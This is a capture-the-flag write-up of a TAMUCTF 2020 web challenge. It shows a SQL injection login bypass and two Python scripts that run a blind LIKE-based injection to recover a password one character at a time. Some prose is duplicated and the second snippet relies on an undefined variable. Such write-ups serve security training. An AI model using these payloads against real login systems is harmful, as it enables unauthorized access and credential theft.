# Password Extraction

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7526FDD9665C1AB1`
> Repository: apoirrier/CTFs-writeups
> Original path: TAMUCTF2020/Web/Password_extraction.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/Web/Password_extraction.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TAMUCTF 2020
**Difficulty:** 

## Description

The owner of this website often reuses passwords. Can you find out the password they are using on this test server? http://passwordextraction.tamuctf.com You do not need to use brute force for this challenge. The website is a simple login form.

## Concept

Reproduce the documented solution for Password Extraction and recover the flag.

## Objective

Reproduce the documented solution for Password Extraction and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)

## Tools

python

## Phases

### exploitation: Solution

The simple SQL injection works: username: admin, password: x' OR '1'='1. We can log in, but we get the message: So let's do a blind SQL injection: we want to guess the password character by character using injections of the type x' OR password LIKE gigem{knownpassword%. Trying with gigem{ at the beginning, this works, so let's script it. First let's retrieve the characters used in password: Then we perform the actual search Flag:

```python
import requests

url = 'http://passwordextraction.tamuctf.com/login.php'
post_data = {'username': 'admin', 'password': "x' or '1'='1"}

valid_char = []

for i in range(33,127):
    c = chr(i)
    # Escape special chars
    if c in ',&?{}()[]-;~|$!>*%_' or i == 92:
        c = chr(92) + c
    post_data['password'] = "' OR password LIKE '%" + c + "%"
    print(post_data)
    x = requests.post(url, data = post_data)
    print(x.text)
    if 'successfully' in x.text:
        valid_char.append(c)
print(valid_char)
```

**Expected:** You've successfully authorized, but that doesn't get you the password.

### exploitation: Solution (command 2)

The simple SQL injection works: username: admin, password: x' OR '1'='1. We can log in, but we get the message: So let's do a blind SQL injection: we want to guess the password character by character using injections of the type x' OR password LIKE gigem{knownpassword%. Trying with gigem{ at the beginning, this works, so let's script it. First let's retrieve the characters used in password: Then we perform the actual search Flag:

```python
while(True):
    for c in '01STYcdeghimoprstu':
        post_data['password'] = "' OR password LIKE '%" + valid + c + "%"
        x = requests.post(url, data = post_data)
        if 'successfully' in x.text:
            valid = valid + c
            print(valid)
            break
```

**Expected:** You've successfully authorized, but that doesn't get you the password.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `TAMUCTF2020/Web/Password_extraction.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/TAMUCTF2020/Web/Password_extraction.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
